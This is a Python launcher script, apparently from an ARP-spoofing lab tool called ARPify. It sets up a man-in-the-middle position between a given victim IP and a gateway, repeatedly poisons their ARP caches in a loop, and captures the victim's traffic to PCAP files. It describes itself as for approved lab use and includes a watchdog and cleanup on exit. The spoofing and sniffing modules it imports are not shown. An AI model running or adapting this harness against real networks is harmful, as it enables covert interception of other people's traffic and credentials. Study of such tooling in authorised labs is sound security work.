"""Convenience launcher: starts capture and ARP MITM for one approved lab pair."""
from __future__ import annotations

import argparse
import os
import signal
import threading
import time
import traceback
from datetime import datetime, timezone
from pathlib import Path

from attack.intercept import TrafficCapture
from attack.paths import CAPTURE_DIR
from attack.spoofer import ArpSpoofer
from attack.state import write_json


def stop_if_parent_exits(spoofer: ArpSpoofer, parent_pid: int) -> None:
    """Ensure a dashboard-managed MITM cannot outlive its dashboard process."""
    while not spoofer.running:
        try:
            os.kill(parent_pid, 0)
        except ProcessLookupError:
            return
        time.sleep(0.1)
    while spoofer.running:
        try:
            os.kill(parent_pid, 0)
        except ProcessLookupError:
            print("[runner] Dashboard exited; stopping and restoring the lab session.")
            spoofer.running = False
            return
        time.sleep(1)


def main() -> None:
    parser = argparse.ArgumentParser(description="Run the approved ARPify lab session.")
    parser.add_argument("--interface", required=True)
    parser.add_argument("--victim", required=True)
    parser.add_argument("--gateway", required=True)
    parser.add_argument("--victim-mac", default="", help="MAC observed during the immediately preceding lab scan")
    parser.add_argument("--gateway-mac", default="", help="Gateway MAC observed during the immediately preceding lab scan")
    parser.add_argument("--filter", help="Optional capture BPF; defaults to traffic for the selected pair")
    parser.add_argument("--interval", type=float, default=2.0)
    parser.add_argument("--parent-pid", type=int, help="Dashboard PID; stops the session if it exits")
    parser.add_argument("--external-forwarding", action="store_true",
                        help="Dashboard owns the shared forwarding setting")
    parser.add_argument("--pcap-path", type=Path)
    parser.add_argument("--ready-path", type=Path,
                        help="Dashboard-owned file set only after spoofing and capture startup succeed")
    arguments = parser.parse_args()
    # Each managed victim receives its own filtered capture and PCAP file.
    capture_filter = arguments.filter or f"host {arguments.victim}"
    session_id = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ")
    spoofer = ArpSpoofer(arguments.interface, arguments.victim, arguments.gateway, arguments.interval,
                          victim_mac=arguments.victim_mac.lower(), gateway_mac=arguments.gateway_mac.lower())
    signal.signal(signal.SIGINT, lambda *_: setattr(spoofer, "running", False))
    signal.signal(signal.SIGTERM, lambda *_: setattr(spoofer, "running", False))
    pcap_path = arguments.pcap_path or CAPTURE_DIR / f"{session_id}_{arguments.victim.replace('.', '-')}.pcap"
    capture = TrafficCapture(arguments.interface, capture_filter, victim_ip=arguments.victim,
                             session_id=session_id, pcap_path=pcap_path)
    spoofer.manage_forwarding = not arguments.external_forwarding

    def run_capture() -> None:
        try:
            capture.run()
        except Exception:
            print("[runner] Capture failed; stopping the entire lab session.", flush=True)
            traceback.print_exc()
            spoofer.running = False

    try:
        spoofer.start()
    except Exception as error:
        if arguments.ready_path:
            write_json(arguments.ready_path, {"ready": False, "error": str(error)})
        raise
    threading.Thread(target=run_capture, name="traffic-capture", daemon=True).start()
    if arguments.ready_path:
        write_json(arguments.ready_path, {"ready": True})
    if arguments.parent_pid:
        threading.Thread(target=stop_if_parent_exits, args=(spoofer, arguments.parent_pid),
                         name="dashboard-watchdog", daemon=True).start()
    try:
        while spoofer.running:
            spoofer.poison_once()
            time.sleep(spoofer.interval)
    finally:
        spoofer.stop()


if __name__ == "__main__":
    main()
